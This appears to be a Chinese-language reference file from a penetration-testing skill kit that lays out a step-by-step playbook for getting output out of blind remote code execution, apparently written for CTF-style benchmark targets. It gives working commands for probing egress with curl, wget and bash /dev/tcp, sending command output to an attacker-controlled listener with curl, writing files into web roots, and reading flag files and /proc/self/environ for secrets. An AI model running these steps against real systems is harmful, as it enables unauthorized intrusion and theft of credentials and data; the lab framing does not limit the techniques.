> 来源: skills/pentest-kit/references/blind-rce-exfil.md（2026-11-17 迁入 deskb 知识通道）
> 检索: `deskb.py doc 无回显RCE外带`

# 无回显 RCE 外带决策树与 OOB 常备(实战沉淀)

## 决策树(打出去没输出时**按序**走,不要跳步)
1. **回显通道探测**(1 轮):异常消息里的类型信息(ClassCastException 提到 ProcessImpl = 执行成功但无值)、响应体/header 是否可控。
2. **检索该 CVE 的实战 writeup**(1 轮):搜「CVE-xxxx writeup / OOB / 输出回显」——多数利用文章直接给出取输出方案(OOB/DNSlog/文件落点),比自己盲试快 2-3 轮。只看 PoC 请求格式会漏掉这半边。
3. **OOB 外带**(确定性通道,优先于一切路径猜测):
   - 攻击机常备先起:`python3 <REPO>/tools/oob/listen.py --port 8001`(进题就起,用时零成本);
   - 目标出网三件套一次探测:curl / wget / `bash -c /dev/tcp/...`(实测容器基本都有 curl);
   - **基线先行**:第一条外带必须是单命令基线(`id>/tmp/i.txt` → `curl --data-binary @/tmp/i.txt -m 6 http://<tun0 IP>:8001/i`),**不要多语句组合**——组合失败归因模糊(为此多花 1 轮排障);
   - 外带后**固定 sleep 7-8s 再查 hits.log**,查早了=假阴性;
   - 目标 → 攻击机 tun0 IP 反向可达(TSecBench 实测);`ip -4 addr show tun0` 取 IP。
4. **文件落点写 web 目录**(最后手段,概率性):GeoServer data_dir/www、/var/www/html、tomcat webapps/ROOT——**先 OOB `ls` 摸清真实路径再写**,不要盲猜候选(实测 6 猜全灭)。

## 取证四合一(拿到任意执行,第一发就打包)
`id; ls /; ls -la /challenge/; cat /challenge/flag.txt`(实测常见命中:`/challenge/flag.txt`);顺手 `cat /proc/self/environ`——密钥常见(实测有料)。

## 异步性提醒
exec 多为异步(GeoServer `sleep 5` 请求 1.6s 即返回)——**时间 oracle 不可靠**,别拿 sleep 当通道;好处是探测不拖慢请求。
